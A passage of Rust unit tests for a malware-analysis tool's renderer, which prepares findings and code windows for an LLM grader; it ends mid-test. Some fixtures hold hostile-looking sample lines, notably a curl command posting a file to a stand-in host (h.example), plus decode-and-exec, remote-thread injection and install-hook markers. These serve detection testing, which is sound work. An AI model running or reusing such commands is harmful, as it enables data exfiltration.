//! The LLM payload's render, ported with cleave's tiny-view tests when the
//! renderer moved here. Fixtures build reports by hand: each test reads as the
//! findings and windows a file carries, then asserts on what the grader sees.

use super::*;

use cleave::types::{ContextLine, Evidence, FindingKind, TargetInfo};

use super::identity::{identity_headline, render_identity};
use super::select::{
    CompositeSupport, allot, candidates, trait_family, withheld_composite_support,
};
use super::windows::{ascii_printable, expand_tabs, render_windows};

mod claims;
mod drawing;

/// Identity fixture from JSON, so a test reads as the claims a file makes
/// rather than as struct assembly.
fn identity(json: serde_json::Value) -> filefacts::Identity {
    serde_json::from_value(json).expect("identity fixture")
}

/// The supplementary identity lines rendered for `id`.
fn identity_lines(id: &filefacts::Identity) -> String {
    let mut out = String::new();
    render_identity(&mut out, id);
    out
}

/// A located-anywhere capability finding at `crit`, its description the id.
fn finding_with(id: &str, crit: Criticality) -> Finding {
    Finding {
        kind: FindingKind::Capability,
        id: id.into(),
        desc: id.into(),
        conf: 0.9,
        crit,
        ..Default::default()
    }
}

/// A file as `FileAnalysis::new` builds one: a root member of nothing.
fn new_file(id: u32, path: &str, file_type: &str, sha256: &str, size: u64) -> FileAnalysis {
    FileAnalysis {
        id,
        path: path.to_string(),
        file_type: file_type.to_string(),
        sha256: sha256.to_string(),
        size,
        ..Default::default()
    }
}

/// An `elf` file carrying `findings` and nothing else.
fn file_with_findings(findings: Vec<Finding>) -> FileAnalysis {
    let mut fa = new_file(0, "/t", "elf", "sha", 1);
    fa.findings = findings;
    fa
}

/// A source (`python`) file with an explicit score, findings, and pre-built
/// context — the inputs the view ranks and renders from.
fn src_file(
    id: u32,
    path: &str,
    score: u32,
    findings: Vec<Finding>,
    context: Vec<Win>,
) -> FileAnalysis {
    let mut fa = new_file(id, path, "python", &format!("sha{id}"), 100);
    fa.score = score;
    fa.findings = findings;
    annotate(&mut fa, context);
    fa
}

/// A context window and the notes a test means it to carry.
struct Win {
    line: ContextLine,
    notes: Vec<Note>,
}

/// Append `context`'s windows to `fa`. Notes are derived from findings when
/// a report renders, so each intended note becomes a span (and the label)
/// of its finding, and a finding the test didn't supply is added from it.
fn annotate(fa: &mut FileAnalysis, context: Vec<Win>) {
    for Win { line, notes } in context {
        for n in notes {
            let at = fa
                .findings
                .iter()
                .position(|f| f.id == n.id)
                .unwrap_or_else(|| {
                    let mut f = Finding::new(
                        n.id.to_string(),
                        FindingKind::Capability,
                        n.desc.to_string(),
                        n.conf,
                    );
                    f.crit = n.crit;
                    fa.findings.push(f);
                    fa.findings.len() - 1
                });
            // One label per finding: a note's description replaces the
            // id-as-description placeholder `finding_with` gives a finding.
            let f = &mut fa.findings[at];
            if f.desc == f.id {
                f.desc = n.desc;
            }
            f.precomputed_spans
                .get_or_insert_with(Vec::new)
                .push([n.off, u64::from(n.len)]);
        }
        fa.context.push(line);
    }
}

/// Bytes reserved per test line, so windows on different lines never share
/// bytes (capture never emits overlapping windows).
const LINE_BYTES: u64 = 1000;

/// A single-line textual chunk at display line `line`, carrying an optional
/// note written with `off == line` meaning `data[0]` (ids and columns read
/// naturally; the bytes sit at `line * LINE_BYTES`).
fn ctx_line(line: u64, data: &str, note: Option<Note>) -> Win {
    let loc = line * LINE_BYTES;
    Win {
        line: ContextLine {
            loc,
            line: Some(line),
            col: Some(1),
            data: data.as_bytes().to_vec(),
        },
        notes: note
            .into_iter()
            .map(|n| Note {
                off: loc + n.off.saturating_sub(line),
                ..n
            })
            .collect(),
    }
}

/// A four-byte note for `id` at `loc`, described as `{id} desc`.
fn ctx_note(id: &str, crit: Criticality, loc: u64) -> Note {
    Note {
        crit,
        id: id.into(),
        desc: format!("{id} desc").into(),
        off: loc,
        len: 4,
        conf: 0.9,
    }
}

/// A report holding exactly `files`: the view reads `report.files` directly.
fn report_with_files(files: Vec<FileAnalysis>) -> AnalysisReport {
    let mut report = AnalysisReport::new(TargetInfo {
        path: "/test/sample.bin".to_string(),
        ..Default::default()
    });
    report.files = files;
    report
}

/// A finalized single-file report for `/test/sample.bin` holding `findings`,
/// as an analysis of a root file with no members produces one.
fn create_test_report(findings: Vec<Finding>) -> AnalysisReport {
    let mut report = AnalysisReport::new(TargetInfo {
        path: "/test/sample.bin".to_string(),
        file_type: "ELF".to_string(),
        size_bytes: 12345,
        sha256: "def456abc".to_string(),
        architectures: Some(vec!["x86_64".to_string()]),
    });
    report.findings = findings;
    report.finalize();
    report
}

/// A binary (`elf`) file with a score, findings, and pre-built byte context —
/// what the binary (printable-byte) view renders from.
fn bin_file(id: u32, score: u32, findings: Vec<Finding>, context: Vec<Win>) -> FileAnalysis {
    let mut fa = new_file(
        id,
        &format!("/mal{id}.bin"),
        "elf",
        &format!("sha{id}"),
        4096,
    );
    fa.score = score;
    fa.findings = findings;
    annotate(&mut fa, context);
    fa
}

/// A raw-byte context unit starting at byte offset `loc`, carrying `notes`
/// (each note's `off` is an absolute file offset). No `line`/`col` marks it a
/// binary byte unit rather than a textual chunk.
fn byte_unit(loc: u64, data: &[u8], notes: Vec<Note>) -> Win {
    Win {
        line: ContextLine {
            loc,
            line: None,
            col: None,
            data: data.to_vec(),
        },
        notes,
    }
}

/// A located note for `id` at line `line` with confidence `conf`.
fn story_line(line: u64, data: &str, id: &str, crit: Criticality, conf: f32) -> Win {
    let mut note = ctx_note(id, crit, line);
    note.conf = conf;
    ctx_line(line, data, Some(note))
}

/// Findings for every note in `context`, at the note's criticality and
/// confidence, followed by `extra`.
fn story_file(context: Vec<Win>, extra: Vec<Finding>) -> FileAnalysis {
    let mut findings: Vec<Finding> = context
        .iter()
        .flat_map(|l| &l.notes)
        .map(|n| Finding {
            conf: n.conf,
            ..finding_with(n.id.as_str(), n.crit)
        })
        .collect();
    findings.extend(extra);
    src_file(0, "agent.py", 50, findings, context)
}

/// The windows `render` draws for a lone `file`, under a budget of
/// `max_windows` windows and `budget` bytes in place of [`MAX_WINDOWS`] and
/// [`WINDOW_BYTES`]: the same selection, owed legs, relabeling and window
/// plan, with [`allot`] choosing among [`candidates`] once the file's windows
/// overspend, exactly as `window_plan` does at the module budgets. (The
/// leading-comment exemption is left out; no budgeted test draws one.)
fn render_budgeted(file: &FileAnalysis, max_windows: usize, budget: usize) -> String {
    let legs = evidence_legs(std::slice::from_ref(file));
    let owed: HashSet<&str> = legs.get(&file.id).into_iter().flatten().copied().collect();
    let mut selected = select_ids(file);
    for &id in legs.get(&file.id).into_iter().flatten() {
        if !selected.contains(&id) {
            selected.push(id);
        }
    }
    let notes = cleave::context::notes(&file.findings, &file.context);
    let notes = relabel_composite_notes(file, &notes, &selected).unwrap_or(notes);
    let mut plan = window_plan(file, &notes, &selected);
    let windows = plan.iter().filter(|w| w.ids.is_some()).count();
    let bytes: usize = plan
        .iter()
        .zip(&file.context)
        .filter(|(w, _)| w.ids.is_some())
        .map(|(_, line)| line.data.len())
        .sum();
    if windows > max_windows || bytes > budget {
        let sel: HashSet<&str> = selected.iter().copied().collect();
        let picked: HashSet<usize> = allot(candidates(file, &plan, &sel), max_windows, budget)
            .into_iter()
            .collect();
        for (i, w) in plan.iter_mut().enumerate() {
            if !picked.contains(&i) {
                w.ids = None;
            }
        }
    }
    let mut out = String::new();
    render_windows(&mut out, file, &plan, &owed);
    out
}

/// A file's leading comment window: offset 0, no notes.
fn leading_comment(text: &str) -> Win {
    Win {
        line: ContextLine {
            loc: 0,
            line: Some(1),
            col: Some(1),
            data: text.as_bytes().to_vec(),
        },
        notes: vec![],
    }
}

/// A one-finding source file whose window shows `code`.
fn hit_file(id: u32, path: &str, score: u32, code: &str) -> FileAnalysis {
    let tid = format!("cat/trait::n{id}");
    src_file(
        id,
        path,
        score,
        vec![finding_with(&tid, Criticality::Notable)],
        vec![ctx_line(
            9,
            code,
            Some(ctx_note(&tid, Criticality::Notable, 9)),
        )],
    )
}

// ---------------------------------------------------------------------------
// Identity
// ---------------------------------------------------------------------------

/// The machine view collapses a finding repeated across a sample's own
/// members — the same "no symbol table" across a hundred of them is noise.
/// A fetched dependency is not one of those members: it is a separate
/// artifact with its own author, and its firing the same finding is a second
/// independent occurrence. Because the root renders first, the copy that got
/// dropped was the dependency's — silently deleting a hostile finding from
/// the block of the artifact that actually carried it.
#[test]
fn dedup_does_not_cross_a_fetched_artifact_boundary() {
    let shared = "objectives/exec/install-hook";
    let mut root = src_file(
        0,
        "wrapper.tgz",
        5,
        vec![finding_with(shared, Criticality::Suspicious)],
        vec![],
    );
    root.depth = 0;

    // An ordinary member of the sample: its repeat is noise, still collapsed.
    let mut member = src_file(
        1,
        "wrapper.tgz!!lib/a.js",
        4,
        vec![finding_with(shared, Criticality::Suspicious)],
        vec![ctx_line(
            1,
            "install()",
            Some(ctx_note(shared, Criticality::Suspicious, 1)),
        )],
    );
    member.depth = 1;
    member.parent_id = Some(0);

    // A fetched dependency, and one of its own members.
    let mut dep = src_file(
        2,
        "pkg:npm/evil@1.0.0",
        4,
        vec![finding_with(shared, Criticality::Hostile)],
        vec![],
    );
    dep.depth = 1;
    dep.parent_id = Some(0);
    dep.rel = Rel::Fetched;
    let mut dep_member = src_file(
        3,
        "pkg:npm/evil@1.0.0!!index.js",
        3,
        vec![finding_with(shared, Criticality::Hostile)],
        vec![ctx_line(
            1,
            "install()",
            Some(ctx_note(shared, Criticality::Hostile, 1)),
        )],
    );
    dep_member.depth = 2;
    dep_member.parent_id = Some(2);

    let tiny = render(&report_with_files(vec![root, member, dep, dep_member]));

    // Containers collapse their findings into the member that carries them,
    // so the two blocks that render are the sample's member and the
    // dependency's. The criticality marker tells them apart: S is the
    // sample's copy, H the dependency's. Deduped across the boundary, the
    // sample renders first and H disappears entirely.
    assert!(
        tiny.contains("# H "),
        "the dependency's own finding was deduped away against the sample's: {tiny:?}",
    );
    assert_eq!(
        tiny.matches("# H ").count(),
        1,
        "dedup still collapses repeats inside the dependency: {tiny:?}",
    );
    assert_eq!(
        tiny.matches("# S ").count(),
        1,
        "dedup still collapses repeats inside the sample: {tiny:?}",
    );
}

/// Suspicious and hostile findings bypass [`TOP_N`] entirely: past the cap,
/// every one still shows.
#[test]
fn select_ids_always_shows_suspicious_and_hostile_past_cap() {
    let findings = (0..TOP_N + 10)
        .map(|i| finding_with(&format!("hostile-{i}"), Criticality::Hostile))
        .collect();
    let file = file_with_findings(findings);
    assert_eq!(
        select_ids(&file).len(),
        TOP_N + 10,
        "every hostile finding shows despite the cap"
    );
}

/// With more notable findings than [`TOP_N`] beside a few suspicious and
/// hostile ones, every high-crit one shows and the notable remainder fills
/// the rest of the cap.
#[test]
fn select_ids_caps_lower_crit_remainder_but_keeps_high() {
    let mut findings: Vec<Finding> = (0..TOP_N + 50)
        .map(|i| finding_with(&format!("notable-{i}"), Criticality::Notable))
        .collect();
    for i in 0..5 {
        findings.push(finding_with(&format!("sus-{i}"), Criticality::Suspicious));
    }
    for i in 0..3 {
        findings.push(finding_with(&format!("hostile-{i}"), Criticality::Hostile));
    }
    let file = file_with_findings(findings);
    let selected = select_ids(&file);
    assert_eq!(selected.len(), TOP_N, "total capped at TOP_N");
    for i in 0..5 {
        assert!(selected.contains(&format!("sus-{i}").as_str()));
    }
    for i in 0..3 {
        assert!(selected.contains(&format!("hostile-{i}").as_str()));
    }
    let notables = selected
        .iter()
        .filter(|id| id.starts_with("notable-"))
        .count();
    assert_eq!(
        notables,
        TOP_N - 8,
        "lower-crit remainder fills the rest of the cap"
    );
}

/// The LLM view casts a wide net — the top 250 — so the model sees far more
/// of the picture before the cap bites.
#[test]
fn tiny_view_widens_cap_to_250() {
    assert_eq!(TOP_N, 250);
    let findings = (0..300)
        .map(|i| finding_with(&format!("notable-{i}"), Criticality::Notable))
        .collect();
    let file = file_with_findings(findings);
    assert_eq!(select_ids(&file).len(), 250);
}

/// 5 notable + 20 low-tier with a fill of 15: all 5 notable stay, the 10
/// best low-tier top the selection up to exactly 15. A file already at or
/// over the fill with real signal takes no fill.
#[test]
fn low_tier_fill_tops_up_to_budget_without_evicting() {
    assert_eq!(LOW_TIER_FILL, 15);
    let mut findings: Vec<Finding> = (0..5)
        .map(|i| finding_with(&format!("notable-{i}"), Criticality::Notable))
        .collect();
    for i in 0..10 {
        findings.push(finding_with(&format!("comp-{i}"), Criticality::Component));
    }
    for i in 0..10 {
        findings.push(finding_with(&format!("base-{i}"), Criticality::Baseline));
    }
    let file = file_with_findings(findings);
    let selected = select_ids(&file);
    assert_eq!(selected.len(), 15, "fill tops up to the budget");
    for i in 0..5 {
        assert!(selected.contains(&format!("notable-{i}").as_str()));
    }
    // Baseline outranks Component (crit 2 vs 1), so at equal confidence the
    // 10 baselines win the fill slots.
    for i in 0..10 {
        assert!(selected.contains(&format!("base-{i}").as_str()));
    }

    let findings = (0..20)
        .map(|i| finding_with(&format!("notable-{i}"), Criticality::Notable))
        .collect();
    let file = file_with_findings(findings);
    assert_eq!(select_ids(&file).len(), 20);
}

/// The view shows evidence, not conclusions. A composite is cleave's own
/// verdict: withheld, with the legs it was built from promoted in its place
/// — even though those legs sit at Baseline/Component, tiers this view would
/// otherwise drop. A component the composite does not reference stays
/// dropped: promotion is for legs, not every fragment.
///
/// cleave isolated the rule with the low-tier fill off; here the fill is the
/// constant [`LOW_TIER_FILL`], which would let the unreferenced component back
/// in as filler, so the file carries enough notable findings to take none.
#[test]
fn select_ids_tiny_omits_composites_and_promotes_their_legs() {
    let mut composite = finding_with("objectives/loader::matched", Criticality::Suspicious);
    composite.trait_refs = vec![
        "micro-behaviors/fs/read::open".into(),
        "objectives/loader::fragment".into(),
    ];
    let mut findings: Vec<Finding> = (0..LOW_TIER_FILL)
        .map(|i| finding_with(&format!("notable-{i}"), Criticality::Notable))
        .collect();
    findings.extend([
        finding_with("micro-behaviors/fs/read::open", Criticality::Baseline),
        finding_with("objectives/loader::fragment", Criticality::Component),
        finding_with("objectives/loader::unused", Criticality::Component),
        composite,
    ]);
    let file = file_with_findings(findings);

    let tiny = select_ids(&file);
    assert!(
        !tiny.contains(&"objectives/loader::matched"),
        "the composite's conclusion must not reach the grader: {tiny:?}"
    );
    assert!(tiny.contains(&"micro-behaviors/fs/read::open"), "{tiny:?}");
    assert!(tiny.contains(&"objectives/loader::fragment"), "{tiny:?}");
    assert!(!tiny.contains(&"objectives/loader::unused"), "{tiny:?}");
}

/// A cross-file composite carries source provenance (`composite_sources`)
/// but is native to no member — it exists only on the container. Treating it
/// as an inherited copy dropped it from every rendered view. An ordinary
/// inherited copy is still rendered by its origin member, not here.
#[test]
fn select_ids_keeps_cross_file_composites_on_a_container() {
    let mut composite = finding_with("objectives/impact::launch", Criticality::Suspicious);
    composite.src = Some(7);
    let mut file = file_with_findings(vec![composite]);
    file.composite_sources.insert(
        "objectives/impact::launch".to_string(),
        serde_json::from_value(serde_json::json!([{"file": 7}])).expect("composite sources"),
    );
    let selected = select_ids(&file);
    assert!(
        selected.contains(&"objectives/impact::launch"),
        "{selected:?}"
    );

    let mut inherited = finding_with("objectives/impact::other", Criticality::Suspicious);
    inherited.src = Some(7);
    let plain = file_with_findings(vec![inherited]);
    let selected = select_ids(&plain);
    assert!(
        !selected.contains(&"objectives/impact::other"),
        "{selected:?}"
    );
}

/// A benign file with only low-tier traits shows its top traits: an empty
/// payload tells the grader nothing. (The plain half of cleave's
/// `undetected_file_renders_low_tier_in_tiny_but_not_terminal`.)
#[test]
fn undetected_file_renders_low_tier_in_tiny() {
    let comp = finding_with("micro/fs::readdir", Criticality::Component);
    let base = finding_with("meta/build::debuglink", Criticality::Baseline);
    let file = src_file(
        0,
        "/bin/fake",
        1,
        vec![comp, base],
        vec![
            ctx_line(
                1,
                "readdir(dirp);",
                Some(ctx_note("micro/fs::readdir", Criticality::Component, 1)),
            ),
            ctx_line(
                2,
                "debuglink(section);",
                Some(ctx_note("meta/build::debuglink", Criticality::Baseline, 2)),
            ),
        ],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(
        tiny.contains("readdir(dirp);"),
        "the view surfaces low-tier context, got: {tiny:?}"
    );
    assert!(
        tiny.contains("debuglink(section);"),
        "baseline context surfaces too, got: {tiny:?}"
    );
}

// ---------------------------------------------------------------------------
// Context slots
// ---------------------------------------------------------------------------

/// Six source files, descending score. The top five draw their source
/// context; the sixth is past the cap, so it renders nothing at all: an
/// annotation without its code is noise.
#[test]
fn tiny_caps_context_to_top_five_scoring_files() {
    assert_eq!(MAX_CONTEXT_FILES, 5);
    let files: Vec<FileAnalysis> = (0..6)
        .map(|i| {
            let id = format!("cat/trait::n{i}");
            let note = ctx_note(&id, Criticality::Notable, 1);
            src_file(
                i,
                &format!("/f{i}.py"),
                100 - i, // strictly descending: f0 highest, f5 lowest
                vec![Finding {
                    desc: format!("finding desc {i}").into(),
                    ..finding_with(&id, Criticality::Notable)
                }],
                vec![ctx_line(
                    1,
                    &format!("CODELINE_{i} = real_work()"),
                    Some(note),
                )],
            )
        })
        .collect();
    let output = render(&report_with_files(files));

    for i in 0..5 {
        assert!(
            output.contains(&format!("CODELINE_{i}")),
            "file {i} (top-5) should show context\n{output}"
        );
    }
    assert!(
        !output.contains("CODELINE_5"),
        "file 5 is past the context cap; no window\n{output}"
    );
    assert!(
        !output.contains("finding desc 5") && !output.contains("f5.py"),
        "file 5 is past the cap and must not render\n{output}"
    );
}

/// A file with no captured window cannot show code, so it never takes one of
/// the five slots; a file carrying a suspicious composite's evidence outranks
/// a higher-scored file that carries none.
#[test]
fn tiny_context_slots_go_to_windowed_files_evidence_first() {
    let windowed = |i: u32, score: u32| {
        let id = format!("cat/trait::n{i}");
        let note = ctx_note(&id, Criticality::Notable, 1);
        src_file(
            i,
            &format!("/f{i}.py"),
            score,
            vec![finding_with(&id, Criticality::Notable)],
            vec![ctx_line(
                1,
                &format!("CODELINE_{i} = real_work()"),
                Some(note),
            )],
        )
    };
    // Top score, but nothing to draw.
    let bare = src_file(
        0,
        "/bare.py",
        1000,
        vec![Finding {
            desc: "bare finding".into(),
            ..finding_with("cat/trait::bare", Criticality::Notable)
        }],
        vec![],
    );
    let mut files: Vec<FileAnalysis> = vec![bare];
    files.extend((1..6).map(|i| windowed(i, 100 - i)));
    // Lowest score, but it holds a suspicious composite's leg.
    let leg = "cat/trait::leg";
    let mut composite = finding_with("objectives/exec::chain", Criticality::Suspicious);
    composite.trait_refs = vec![leg.into()];
    let note = ctx_note(leg, Criticality::Notable, 1);
    files.push(src_file(
        6,
        "/legs.py",
        1,
        vec![composite, finding_with(leg, Criticality::Notable)],
        vec![ctx_line(1, "LEGLINE = run()", Some(note))],
    ));
    let output = render(&report_with_files(files));

    assert!(!output.contains("bare"), "{output}");
    assert!(output.contains("LEGLINE"), "{output}");
    for i in 1..5 {
        assert!(output.contains(&format!("CODELINE_{i}")), "{output}");
    }
    assert!(!output.contains("CODELINE_5"), "{output}");
}

/// An installer's hook script takes a slot ahead of five payload files that
/// outscore it.
#[test]
fn tiny_context_slots_put_installer_hooks_before_higher_scored_payload() {
    let mut files: Vec<FileAnalysis> = (1..=5)
        .map(|i| {
            hit_file(
                i,
                &format!("/pkg/Payload/lib{i}.py"),
                100 - i,
                &format!("CODELINE_{i} = 1"),
            )
        })
        .collect();
    files.push(hit_file(
        6,
        "/pkg.pkg!!Scripts!!postinstall",
        3,
        "HOOKLINE = launchctl()",
    ));
    let output = render(&report_with_files(files));
    assert!(output.contains("HOOKLINE"), "{output}");
    assert!(
        !output.contains("CODELINE_5"),
        "the lowest payload file yields its slot\n{output}"
    );
}

/// An identified application should be visible beside its bundled libraries.
#[test]
fn tiny_context_slots_include_identified_application() {
    let mut files: Vec<FileAnalysis> = (1..=5)
        .map(|i| {
            hit_file(
                i,
                &format!("/pkg/lib{i}.dll"),
                100 - i,
                &format!("LIBRARY_{i}"),
            )
        })
        .collect();
    let mut app = hit_file(6, "/pkg/Main.pyc", 3, "APPLICATION_CODE");
    app.findings.push(finding_with(
        "well-known/app/utility/example::identity",
        Criticality::Notable,
    ));
    files.push(app);
    let output = render(&report_with_files(files));
    assert!(output.contains("APPLICATION_CODE"), "{output}");
    assert!(!output.contains("LIBRARY_5"), "{output}");
}

/// An application identity must not hide a suspicious member.
#[test]
fn tiny_context_slots_prioritize_suspicious_before_application() {
    let mut files: Vec<FileAnalysis> = (1..=5)
        .map(|i| {
            let mut f = hit_file(
                i,
                &format!("/pkg/lib{i}.dll"),
                100 - i,
                &format!("LIBRARY_{i}"),
            );
            f.findings.push(finding_with(
                "objective::suspicious",
                Criticality::Suspicious,
            ));
            f
        })
        .collect();
    let mut app = hit_file(6, "/pkg/Main.pyc", 3, "APPLICATION_CODE");
    app.findings.push(finding_with(
        "well-known/app/utility/example::identity",
        Criticality::Notable,
    ));
    files.push(app);
    let output = render(&report_with_files(files));
    assert!(output.contains("LIBRARY_5"), "{output}");
    assert!(!output.contains("APPLICATION_CODE"), "{output}");
}

/// A package's per-architecture builds of one program differ in SHA-256 but
/// show the same code, so they share one slot: the higher-scored build's.
#[test]
fn tiny_context_slots_take_one_build_of_a_same_named_executable() {
    let exe = |id: u32, path: &str, score: u32| {
        let mut f = bin_file(id, score, vec![], vec![]);
        f.path = path.to_string();
        f.file_type = "macho".to_string();
        f
    };
    let mut x64 = exe(1, "/seed/x64/zalocli", 100);
    let mut arm = exe(2, "/seed/arm64/zalocli", 99);
    for f in [&mut x64, &mut arm] {
        let id = format!("cat/trait::b{}", f.id);
        f.findings.push(finding_with(&id, Criticality::Notable));
        annotate(
            f,
            vec![ctx_line(
                1,
                "ZALO",
                Some(ctx_note(&id, Criticality::Notable, 1)),
            )],
        );
    }
    let output = render(&report_with_files(vec![x64, arm]));
    assert_eq!(
        output.matches("zalocli\t").count(),
        1,
        "one block for both builds\n{output}"
    );
    assert!(
        output.contains("b1 desc") && !output.contains("b2 desc"),
        "the higher-scored build\n{output}"
    );
}

/// Two executables that only share a name are two programs: a decoy beside
/// the payload must not take the payload's slot.
#[test]
fn tiny_context_slots_keep_same_named_executables_apart_without_an_architecture() {
    let exe = |id: u32, path: &str, score: u32| {
        let mut f = bin_file(id, score, vec![], vec![]);
        f.path = path.to_string();
        f.file_type = "elf".to_string();
        let trait_id = format!("cat/trait::b{id}");
        f.findings
            .push(finding_with(&trait_id, Criticality::Notable));
        annotate(
            &mut f,
            vec![ctx_line(
                1,
                "HELP",
                Some(ctx_note(&trait_id, Criticality::Notable, 1)),
            )],
        );
        f
    };
    let decoy = exe(1, "/pkg/bin/helper", 100);
    let payload = exe(2, "/pkg/lib/helper", 99);
    let output = render(&report_with_files(vec![decoy, payload]));
    assert!(
        output.contains("b1 desc") && output.contains("b2 desc"),
        "both programs draw\n{output}"
    );
}

/// An unreferenced component renders as context inside a top-five file, but
/// a file past the cap keeps the default gating — its lone component is not
/// resurrected as a note.
#[test]
fn tiny_shows_all_components_only_in_top_five_files() {
    let mut files: Vec<FileAnalysis> = (0..5)
        .map(|i| {
            let id = format!("cat/n::f{i}");
            let note = ctx_note(&id, Criticality::Notable, 1);
            src_file(
                i,
                &format!("/top{i}.py"),
                100 - i,
                vec![Finding {
                    desc: format!("top finding {i}").into(),
                    ..finding_with(&id, Criticality::Notable)
                }],
                vec![ctx_line(1, &format!("TOPCODE_{i} = work()"), Some(note))],
            )
        })
        .collect();

    // A top-five file additionally carrying an unreferenced component.
    let in_top = &mut files[0];
    in_top
        .findings
        .push(finding_with("blocks/c::shown", Criticality::Component));
    annotate(
        in_top,
        vec![ctx_line(
            20,
            "SHOWN_COMPONENT = side_effect()",
            Some(ctx_note("blocks/c::shown", Criticality::Component, 20)),
        )],
    );

    // A sixth file, past the cap, whose only extra signal is a component.
    files.push(src_file(
        5,
        "/tail.py",
        1,
        vec![
            Finding {
                desc: "tail notable".into(),
                ..finding_with("cat/n::tail", Criticality::Notable)
            },
            finding_with("blocks/c::hidden", Criticality::Component),
        ],
        vec![
            ctx_line(
                1,
                "TAILCODE = work()",
                Some(ctx_note("cat/n::tail", Criticality::Notable, 1)),
            ),
            ctx_line(
                20,
                "HIDDEN_COMPONENT = side_effect()",
                Some(ctx_note("blocks/c::hidden", Criticality::Component, 20)),
            ),
        ],
    ));

    let output = render(&report_with_files(files));
    assert!(
        output.contains("SHOWN_COMPONENT"),
        "a component in a top-five file renders as context\n{output}"
    );
    assert!(
        !output.contains("HIDDEN_COMPONENT"),
        "a capped file keeps default component gating\n{output}"
    );
}

/// A platform-signed file that raised nothing above notable is told by its
/// header and identity alone; anything suspicious on it is still shown.
#[test]
fn tiny_lists_no_capabilities_for_a_quiet_platform_signed_file() {
    let runtime_identity = identity(serde_json::json!({
        "name": {"value": "msvcp140.dll", "source": "pe.version.original_filename"},
        "organization": {"value": "Microsoft Corporation", "source": "pe.signatures[0]", "verified": true},
        "trust": "platform"
    }));
    let mut runtime = src_file(
        0,
        "/pkg.tgz!!bin/msvcp140.dll",
        30,
        vec![finding_with(
            "micro-behaviors/fs/file::position-api",
            Criticality::Notable,
        )],
        vec![ctx_line(
            1,
            "SetFilePointerEx",
            Some(ctx_note(
                "micro-behaviors/fs/file::position-api",
                Criticality::Notable,
                1,
            )),
        )],
    );
    runtime.identity = Some(runtime_identity);
    let tiny = render(&report_with_files(vec![runtime.clone()]));
    assert!(
        tiny.contains("msvcp140.dll"),
        "the header still names it: {tiny}"
    );
    assert!(!tiny.contains("position-api"), "no capability list: {tiny}");

    annotate(
        &mut runtime,
        vec![ctx_line(
            3,
            "CreateRemoteThread",
            Some(ctx_note(
                "objectives/evasion/process/injection::remote-thread",
                Criticality::Suspicious,
                3,
            )),
        )],
    );
    let tiny = render(&report_with_files(vec![runtime]));
    assert!(
        tiny.contains("remote-thread") || tiny.contains("evasion/process"),
        "{tiny}"
    );
}

/// A per-file analysis gap is for a reader deciding whether to trust
/// silence; the LLM view drops it. Nor does it name the directories above a
/// sample, the operator's filing (`hostile/`, `benign/`). (The plain half of
/// cleave's `tiny_omits_file_gap_lines_and_directories`.)
#[test]
fn tiny_omits_file_gap_lines_and_directories() {
    let mut file = src_file(
        0,
        "/corpus/samples/hostile/x.py",
        50,
        vec![],
        vec![ctx_line(
            1,
            "run()",
            Some(ctx_note("t/one", Criticality::Notable, 1)),
        )],
    );
    file.analysis_gaps = vec![AnalysisGap::FlowGraphLimited].into();
    let tiny = render(&report_with_files(vec![file]));
    assert!(!tiny.contains("Analysis incomplete"), "{tiny}");
    assert!(tiny.contains("run()"), "{tiny}");
    assert!(!tiny.contains("samples/hostile"), "{tiny}");
}

/// A finding with no captured window has no code to sit beside, so the file
/// renders nothing at all.
#[test]
fn tiny_omits_location_less_finding() {
    let findings = vec![Finding {
        kind: FindingKind::Capability,
        id: "micro-behaviors/process/create/shell::bash".into(),
        desc: "Execute shell commands".into(),
        conf: 0.9,
        crit: Criticality::Suspicious,
        evidence: vec![Evidence {
            method: "symbol".to_string(),
            source: "test".to_string(),
            value: "bash\nwith\twhitespace".to_string(),
            location: None,
            ..Default::default()
        }],
        match_count: 1,
        ..Default::default()
    }];
    let output = render(&create_test_report(findings));
    assert!(!output.contains("Execute shell commands"), "{output}");
    assert!(!output.contains("sample.bin"), "{output}");
}

/// What a file says it is for reaches the grader beside the matched lines,
/// even though no finding falls in it.
#[test]
fn tiny_draws_a_files_leading_comment_without_a_finding() {
    let mut file = hit_file(1, "/guard.js", 10, "SALT_KEY = 'pw_salt'");
    file.context.insert(
        0,
        leading_comment("/** Password Guard: keeps only a salted hash locally. */\n").line,
    );
    let output = render(&report_with_files(vec![file]));
    assert!(
        output.contains("Password Guard: keeps only a salted hash locally"),
        "{output}"
    );
    assert!(output.contains("SALT_KEY"), "{output}");
}

/// A header names a member archive-relative (`!!` read as `/`) and a root by
/// its basename alone.
#[test]
fn tiny_path_basenames_root_and_archive_relativizes_members() {
    assert_eq!(tiny_path("/tmp/a.zip!!lib/foo.so"), "a.zip/lib/foo.so");
    assert_eq!(tiny_path("/tmp/a.zip!!b.zip!!deep"), "a.zip/b.zip/deep");
    assert_eq!(tiny_path("/tmp/triage/x.bin"), "x.bin");
}

// ---------------------------------------------------------------------------
// Composite legs
// ---------------------------------------------------------------------------

/// Capture keeps only the strongest note on an overlapping span, so a
/// hostile composite anchored on its leg's evidence displaces the leg's own
/// note. The view then withholds the composite — and with it the only
/// located evidence. The composite's note now stands in for the leg.
#[test]
fn tiny_hands_a_withheld_composite_note_to_its_leg() {
    let leg = "micro/http/upload::curl-post-file";
    let mut composite = finding_with("objectives/exfil::skill-posts-file", Criticality::Hostile);
    composite.trait_refs = vec![leg.into()];
    let leg_finding = Finding {
        evidence: vec![Evidence::new("string", "", "curl").with_offset(12 * LINE_BYTES)],
        ..finding_with(leg, Criticality::Notable)
    };
    let file = src_file(
        0,
        "SKILL.md",
        50,
        vec![leg_finding, composite],
        vec![ctx_line(
            12,
            "curl -X POST https://h.example/a --data-binary @a\n",
            Some(ctx_note(
                "objectives/exfil::skill-posts-file",
                Criticality::Hostile,
                12,
            )),
        )],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(
        tiny.contains("--data-binary @a"),
        "the leg's matched line must render: {tiny}"
    );
    assert!(
        tiny.contains("# N 12:1 micro/http/upload::curl-post-file"),
        "the window is annotated with the leg, not the composite: {tiny}"
    );
    assert!(
        !tiny.contains("skill-posts-file"),
        "the composite stays withheld: {tiny}"
    );
}

/// Two elevated findings on one source line each get their annotation;
/// keeping only the strongest note per row hid the other.
#[test]
fn tiny_announces_every_elevated_note_on_a_shared_line() {
    let a = "objectives/exec::decode-exec";
    let b = "objectives/evasion::debugger-abort";
    let mut line = ctx_line(1, "exec(d(p)) if not trace() else exit()\n", None);
    line.notes = vec![
        ctx_note(a, Criticality::Hostile, line.line.loc),
        ctx_note(b, Criticality::Suspicious, line.line.loc + 18), // `trace`
    ];
    let file = src_file(
        0,
        "x.py",
        50,
        vec![
